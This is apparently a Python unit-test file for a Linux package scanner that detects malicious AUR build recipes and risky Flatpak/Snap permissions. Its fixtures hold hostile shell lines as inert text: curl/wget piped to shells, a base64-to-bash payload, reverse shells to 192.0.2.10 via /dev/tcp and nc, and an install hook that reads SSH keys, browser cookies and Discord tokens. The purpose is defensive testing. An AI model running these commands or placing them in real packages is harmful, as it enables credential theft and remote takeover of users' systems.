# SPDX-License-Identifier: GPL-2.0-only WITH OpenSSL-exception
# Copyright (C) 2026 David Watters
"""Package Guard + harmless Attack-Pattern Test Bench.

Every "attack" here is plain text inside a temporary PKGBUILD / .install file, or canned output of
`flatpak` / `snap`. Nothing is built, installed, downloaded or run: the files are only READ by the
scanner, and the download addresses use the reserved example domains / documentation IP ranges.
Run:  work/python/bin/python3 tests/test_pkgscan.py"""
import os, sys, tempfile, shutil, subprocess, unittest
from pathlib import Path

TMP_HOME = tempfile.mkdtemp(prefix="lg-pkg-home-")
os.environ["HOME"] = TMP_HOME
for v in ("XDG_DATA_HOME", "XDG_CONFIG_HOME"):
    os.environ.pop(v, None)
W = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, os.path.join(W, "src"))
os.environ["LG_NO_UPDATE_CHECK"] = "1"
os.environ["LG_NO_TRAY"] = "1"
os.environ["QT_QPA_PLATFORM"] = "offscreen"

from linuxguard import pkgscan, cli  # noqa: E402


def cats(findings):
    return {f.category for f in findings}


def header(name):
    return (f"# Maintainer: Test <test@example.com>\n"
            f"pkgname={name}\n"
            "pkgver=1.2.3\n"
            "pkgrel=1\n"
            "pkgdesc='A test package'\n"
            "arch=('x86_64')\n"
            "url='https://example.com/'\n"
            "license=('MIT')\n"
            "depends=('glibc')\n")


CLEAN = header("hello-tool") + """source=("https://example.com/hello-tool-1.2.3.tar.gz")
sha256sums=('0000000000000000000000000000000000000000000000000000000000000000')

build() {
  cd "$pkgname-$pkgver"
  make
}

package() {
  cd "$pkgname-$pkgver"
  install -Dm755 hello-tool "$pkgdir/usr/bin/hello-tool"
  install -Dm644 LICENSE "$pkgdir/usr/share/licenses/$pkgname/LICENSE"
  install -Dm644 hello.service "$pkgdir/usr/lib/systemd/user/hello.service"
  install -Dm644 bash-completion "$pkgdir/usr/share/bash-completion/completions/hello-tool"
}
"""

# ---- harmless mock attack patterns (text only) ----
CURL_SH = header("mock-dropper") + """build() {
  curl -fsSL https://downloads.example.com/setup.sh | bash
}
"""
WGET_PY = header("mock-dropper2") + """build() {
  wget -qO- https://downloads.example.com/x.py | python3
}
"""
B64_BASH = header("mock-obfuscated") + """build() {
  echo 'ZWNobyBoYXJtbGVzcw==' | base64 -d | bash
}
"""
XXD_SH = header("mock-obfuscated2") + """build() {
  xxd -r -p payload.hex | sh
}
"""
ONION_TMP = header("mock-onion") + """build() {
  curl -fsSL http://mockhiddenservice234567.onion/payload -o /tmp/.mock-payload
  chmod +x /tmp/.mock-payload
}
"""
NPM_STEALER = header("mock-npm") + """build() {
  npm install atomic-lockfile
}
"""
NPM_INSTALL_HOOK = """post_install() {
  cat > package.json <<'JSON'
{ "scripts": { "preinstall": "node steal.js" } }
JSON
  cat ~/.ssh/id_rsa
  cat ~/.ssh/known_hosts
  cp "$HOME/.config/google-chrome/Default/Cookies" /tmp/.c
  grep -r token "$HOME/.config/discord/Local Storage/leveldb"
}
"""
REV_DEVTCP = header("mock-rev") + """build() {
  bash -i >& /dev/tcp/192.0.2.10/4444 0>&1
}
"""
REV_PY = header("mock-rev2") + """build() {
  python3 -c 'import pty; pty.spawn("/bin/sh")'
}
"""
REV_NC = header("mock-rev3") + """build() {
  nc -e /bin/sh 192.0.2.10 4444
}
"""
PERSIST = """post_install() {
  echo 'mock-harmless' >> ~/.bashrc
  mkdir -p "$HOME/.config/systemd/user"
  cp mock.service "$HOME/.config/systemd/user/mock.service"
  crontab /tmp/mock-cron
}
"""
TYPO_YAY = header("yay-helper-bin") + "build() {\n  make\n}\n"
TYPO_PARU = header("paru-fix") + "build() {\n  make\n}\n"

FLATPAK_RISKY = """[Context]
shared=ipc;network;
sockets=x11;wayland;session-bus;
devices=all;
filesystems=host;xdg-download;

[Session Bus Policy]
org.freedesktop.Flatpak=talk
org.freedesktop.Notifications=talk
"""
FLATPAK_SSH_MANIFEST = """{
  "app-id": "com.example.Mock",
  "finish-args": [
    "--share=network",
    "--filesystem=~/.ssh",
    "--talk-name=org.freedesktop.Flatpak"
  ]
}
"""
FLATPAK_CLEAN = """[Context]
shared=ipc;
sockets=wayland;
devices=dri;
filesystems=xdg-download;

[Session Bus Policy]
org.freedesktop.Notifications=talk
"""
SNAP_LIST = """Name     Version   Rev    Tracking       Publisher    Notes
core22   20260101  100    latest/stable  canonical**  base
mockide  1.0       42     latest/stable  mockdev**    classic
firefox  140.0     5000   latest/stable  mozilla**    -
"""
SNAP_CONN = """Interface                 Plug                        Slot                       Notes
home                      firefox:home                :home                      -
network                   firefox:network             :network                   -
personal-files            mockide:dot-config          :personal-files            manual
ssh-keys                  mockide:ssh-keys            :ssh-keys                  manual
password-manager-service  mockide:password-manager    :password-manager-service  manual
audio-playback            mockide:audio               -                          -
"""
SNAP_LIST_CLEAN = """Name     Version  Rev   Tracking       Publisher   Notes
firefox  140.0    5000  latest/stable  mozilla**   -
"""
SNAP_CONN_CLEAN = """Interface       Plug              Slot             Notes
network         firefox:network   :network         -
audio-playback  firefox:audio     :audio-playback  -
"""


class FakeRun:
    """Stands in for flatpak/snap: returns canned text, records the commands."""
    def __init__(self, answers):
        self.answers = answers
        self.calls = []

    def __call__(self, cmd, **kw):
        self.calls.append(list(cmd))
        key = " ".join(cmd)
        for k, (rc, out) in self.answers.items():
            if k in key:
                return subprocess.CompletedProcess(cmd, rc, out, "")
        return subprocess.CompletedProcess(cmd, 1, "", "unexpected")


class T01CleanRecipe(unittest.TestCase):
    def test_clean_pkgbuild_has_no_false_positives(self):
        self.assertEqual(pkgscan.scan_pkgbuild_text(CLEAN, "PKGBUILD"), [])

    def test_real_helper_names_are_not_typosquats(self):
        for n in ("yay", "yay-bin", "paru", "paru-bin", "trizen", "pikaur", "aura", "aura-bin"):
            self.assertIsNone(pkgscan.typosquat_of(n), n)

    def test_comments_are_ignored(self):
        txt = CLEAN + "# curl https://example.com/x | bash\n"
        self.assertEqual(pkgscan.scan_pkgbuild_text(txt), [])


class T02AurDroppers(unittest.TestCase):
    def test_curl_pipe_sh(self):
        f = pkgscan.scan_pkgbuild_text(CURL_SH)
        self.assertIn("download-and-run", cats(f))
        self.assertTrue(any(x.severity == "high" for x in f))

    def test_wget_pipe_python(self):
        self.assertIn("download-and-run", cats(pkgscan.scan_pkgbuild_text(WGET_PY)))

    def test_line_continuation_is_joined(self):
        txt = header("mock-cont") + "build() {\n  curl -fsSL https://example.com/a \\\\\n    | sh\n}\n"
        self.assertIn("download-and-run", cats(pkgscan.scan_pkgbuild_text(txt)))

    def test_base64_pipe_bash(self):
        f = pkgscan.scan_pkgbuild_text(B64_BASH)
        self.assertIn("obfuscated-payload", cats(f))
        self.assertTrue(all(x.why for x in f))

    def test_xxd_pipe_sh(self):
        self.assertIn("obfuscated-payload", cats(pkgscan.scan_pkgbuild_text(XXD_SH)))

    def test_onion_dropper_into_tmp(self):
        f = pkgscan.scan_pkgbuild_text(ONION_TMP)
        c = cats(f)
        self.assertIn("hidden-download", c)
        self.assertIn("hidden-drop", c)
        self.assertTrue(any(x.severity == "high" and x.category == "hidden-download" for x in f))

    def test_raw_ip_download(self):
        txt = header("mock-ip") + "source=('http://192.0.2.55/tool.tar.gz')\n"
        self.assertIn("hidden-download", cats(pkgscan.scan_pkgbuild_text(txt)))


class T03StealersShellsPersistence(unittest.TestCase):
    def test_npm_supply_chain_package(self):
        f = pkgscan.scan_pkgbuild_text(NPM_STEALER)
        self.assertIn("supply-chain-package", cats(f))

    def test_npm_preinstall_infostealer_install_script(self):
        f = pkgscan.scan_pkgbuild_text(NPM_INSTALL_HOOK, "mock.install")
        c = cats(f)
        self.assertIn("install-hook", c)
        self.assertIn("credential-theft", c)
        text = " ".join(x.text for x in f)
        self.assertIn("id_rsa", text)
        self.assertIn("known_hosts", text)
        self.assertIn("Cookies", text)

    def test_reverse_shell_dev_tcp(self):
        self.assertIn("reverse-shell", cats(pkgscan.scan_pkgbuild_text(REV_DEVTCP)))

    def test_reverse_shell_python_pty(self):
        self.assertIn("reverse-shell", cats(pkgscan.scan_pkgbuild_text(REV_PY)))

    def test_reverse_shell_nc_e(self):
        self.assertIn("reverse-shell", cats(pkgscan.scan_pkgbuild_text(REV_NC)))

    def test_persistence_bashrc_systemd_crontab(self):
        f = pkgscan.scan_pkgbuild_text(PERSIST, "mock.install")
        p = [x for x in f if x.category == "persistence"]
        joined = " ".join(x.text for x in p)
        self.assertIn(".bashrc", joined)
        self.assertIn("systemd/user", joined)
        self.assertIn("crontab", joined)

    def test_typosquat_helper_names(self):
        self.assertEqual(pkgscan.typosquat_of("yay-helper-bin"), "yay")
        self.assertEqual(pkgscan.typosquat_of("paru-fix"), "paru")
        self.assertIn("typosquatting", cats(pkgscan.scan_pkgbuild_text(TYPO_YAY)))
        self.assertIn("typosquatting", cats(pkgscan.scan_pkgbuild_text(TYPO_PARU)))


class T04FilesAndCaches(unittest.TestCase):
    def setUp(self):
        self.d = Path(tempfile.mkdtemp(prefix="lg-pkg-"))

    def tearDown(self):
        shutil.rmtree(self.d, ignore_errors=True)

    def test_scan_file_and_folder(self):
        (self.d / "PKGBUILD").write_text(CURL_SH)
        (self.d / "mock.install").write_text(PERSIST)
        rep = pkgscan.scan_pkgbuild_file(self.d / "PKGBUILD")
        self.assertEqual(len(rep.checked), 1)
        self.assertIn("download-and-run", cats(rep.findings))
        rep = pkgscan.scan_pkgbuild_file(self.d)
        self.assertEqual(len(rep.checked), 2)
        self.assertIn("persistence", cats(rep.findings))

    def test_missing_path_is_reported_not_crash(self):
        rep = pkgscan.scan_pkgbuild_file(self.d / "nope")
        self.assertEqual(rep.checked, [])
        self.assertTrue(rep.notes)

    def test_aur_cache_discovery(self):
        home = self.d / "home"
        for helper, name, text in (("yay", "mock-dropper", CURL_SH), ("paru", "yay-helper-bin", TYPO_YAY),
                                   ("trizen", "hello-tool", CLEAN)):
            sub = "clone/" if helper == "paru" else ""
            p = home / ".cache" / helper / sub / name
            p.mkdir(parents=True)
            (p / "PKGBUILD").write_text(text)
        rep = pkgscan.scan_aur_caches(home)
        self.assertEqual(len(rep.checked), 3)
        c = cats(rep.findings)
        self.assertIn("download-and-run", c)
        self.assertIn("typosquatting", c)
        self.assertFalse(any("hello-tool" in f.where for f in rep.findings))

    def test_no_cache_is_fine(self):
        rep = pkgscan.scan_aur_caches(self.d / "empty-home")
        self.assertEqual(rep.findings, [])
        self.assertTrue(rep.notes)


class T05Flatpak(unittest.TestCase):
    def test_risky_permissions(self):
        f = pkgscan.parse_flatpak_permissions(FLATPAK_RISKY, "com.example.Risky")
        c = cats(f)
        self.assertIn("flatpak-filesystem", c)
        self.assertIn("flatpak-sandbox-escape", c)
        self.assertIn("flatpak-devices", c)
        self.assertIn("flatpak-session-bus", c)
        self.assertTrue(any(x.severity == "high" and "host" in x.text for x in f))

    def test_manifest_ssh_and_flatpak_talk(self):
        f = pkgscan.parse_flatpak_permissions(FLATPAK_SSH_MANIFEST, "com.example.Mock")
        self.assertIn("flatpak-secrets", cats(f))
        self.assertIn("flatpak-sandbox-escape", cats(f))

    def test_clean_sandboxed_flatpak(self):
        self.assertEqual(pkgscan.parse_flatpak_permissions(FLATPAK_CLEAN, "com.example.Clean"), [])

    def test_audit_with_fake_flatpak(self):
        fake = FakeRun({"list --app": (0, "com.example.Risky\tRisky\tstable\ncom.example.Clean\tClean\tstable\n"),
                        "show-permissions com.example.Risky": (0, FLATPAK_RISKY),
                        "show-permissions com.example.Clean": (0, FLATPAK_CLEAN)})
        rep = pkgscan.audit_flatpaks(fake)
        self.assertEqual(len(rep.checked), 2)
        self.assertTrue(rep.high)
        self.assertFalse(any("Clean" in f.where for f in rep.findings))

    def test_flatpak_missing_is_skipped(self):
        fake = FakeRun({"list": (127, "")})
        rep = pkgscan.audit_flatpaks(fake)
        self.assertEqual(rep.findings, [])
        self.assertTrue(any("skipped" in n for n in rep.notes))


class T06Snap(unittest.TestCase):
    def test_classic_snap_flagged(self):
        snaps, f = pkgscan.parse_snap_list(SNAP_LIST)
        self.assertEqual([n for n, _ in snaps], ["core22", "mockide", "firefox"])
        self.assertEqual([x.where for x in f], ["snap:mockide"])
        self.assertEqual(f[0].category, "snap-classic")

    def test_risky_connected_interfaces(self):
        f = pkgscan.parse_snap_connections(SNAP_CONN)
        risky = {x.text.split()[0] for x in f if x.severity in ("high", "medium")}
        self.assertEqual(risky, {"personal-files", "ssh-keys", "password-manager-service"})
        self.assertFalse(any("audio-playback" in x.text for x in f))   # not connected

    def test_clean_strict_snap(self):
        _, f = pkgscan.parse_snap_list(SNAP_LIST_CLEAN)
        self.assertEqual(f, [])
        self.assertEqual([x for x in pkgscan.parse_snap_connections(SNAP_CONN_CLEAN)
                          if x.severity != "info"], [])

    def test_audit_with_fake_snap_and_dirs(self):
        home = Path(tempfile.mkdtemp(prefix="lg-snap-"))
        try:
            (home / "snap" / "mockide").mkdir(parents=True)
            fake = FakeRun({"snap list": (0, SNAP_LIST), "snap connections": (0, SNAP_CONN)})
            rep = pkgscan.audit_snaps(fake, home)
            self.assertEqual(len(rep.checked), 3)
            self.assertIn("snap-classic", cats(rep.findings))
            self.assertIn("snap-interface", cats(rep.findings))
            self.assertEqual(rep.snap_dirs, [str(home / "snap" / "mockide")])
        finally:
            shutil.rmtree(home, ignore_errors=True)

    def test_snap_missing_is_skipped(self):
        rep = pkgscan.audit_snaps(FakeRun({"snap list": (127, "")}), TMP_HOME)
        self.assertEqual(rep.findings, [])
        self.assertTrue(any("skipped" in n for n in rep.notes))


class T07Cli(unittest.TestCase):
    def setUp(self):
        self.d = Path(tempfile.mkdtemp(prefix="lg-pkg-cli-"))

    def tearDown(self):
        shutil.rmtree(self.d, ignore_errors=True)

    def run_cli(self, *args):
        env = dict(os.environ, PYTHONPATH=os.path.join(W, "src"))
        r = subprocess.run([sys.executable, "-c", "import sys; from linuxguard import cli; sys.exit(cli.main())",
                            *args], env=env, capture_output=True, text=True, timeout=120)
        return r.returncode, r.stdout + r.stderr

    def test_scan_pkg_clean_and_bad(self):
        good = self.d / "good"
        good.mkdir()
        (good / "PKGBUILD").write_text(CLEAN)
        rc, out = self.run_cli("scan-pkg", str(good))
        self.assertEqual(rc, 0, out)
        self.assertIn("nothing suspicious", out)
        bad = self.d / "PKGBUILD"
        bad.write_text(B64_BASH)
        rc, out = self.run_cli("scan-pkg", str(bad))
        self.assertEqual(rc, 1, out)
        self.assertIn("obfuscated-payload", out)
        rc, out = self.run_cli("scan-pkg", str(self.d / "missing"))
        self.assertEqual(rc, 2, out)

    def test_packages_command_runs(self):
        rc, out = self.run_cli("packages")
        self.assertIn(rc, (0, 1), out)
        self.assertIn("Package Guard", out)
        self.assertIn("Result:", out)

    def test_help_lists_new_commands(self):
        rc, out = self.run_cli("--help")
        self.assertIn("packages", out)
        self.assertIn("scan-pkg", out)


class T08Gui(unittest.TestCase):
    def test_package_guard_button_and_tab_do_not_widen_window(self):
        try:
            from PySide6.QtWidgets import QApplication
        except ImportError:
            self.skipTest("PySide6 not installed")
        import time
        from linuxguard import gui
        app = QApplication.instance() or QApplication([])
        w = gui.Main()
        w.resize(1040, 760)
        w.show()
        app.processEvents()
        self.assertIn(w.b_pkg, w.action_buttons)
        self.assertIn("Package Guard", [w.tabs.tabText(i) for i in range(w.tabs.count())])
        before = w.width()
        long_dir = "/home/david/.cache/yay/" + "very-long-folder-name/" * 12
        rep = pkgscan.PackageReport()
        rep.checked.append(long_dir + "PKGBUILD")
        rep.findings = pkgscan.scan_pkgbuild_text(CURL_SH, long_dir + "PKGBUILD")
        rep.notes = ["AUR cache " + long_dir + ": 1 recipe file(s) screened."]
        w._pkg_rep = rep
        w._show_pkg_report("Package Guard")
        app.processEvents()
        self.assertEqual(w.pkg_table.rowCount(), len(rep.findings))
        self.assertEqual(w.width(), before)
        self.assertFalse(w.centralWidget().horizontalScrollBar().isVisible())
        self.assertEqual(w.pkg_summary.minimumSizeHint().width(), 0)
        deadline = time.time() + 30
        while w.worker and w.worker.isRunning() and time.time() < deadline:
            app.processEvents()
            time.sleep(0.05)
        w.timer.stop()
        w.close()


if __name__ == "__main__":
    unittest.main(verbosity=2)
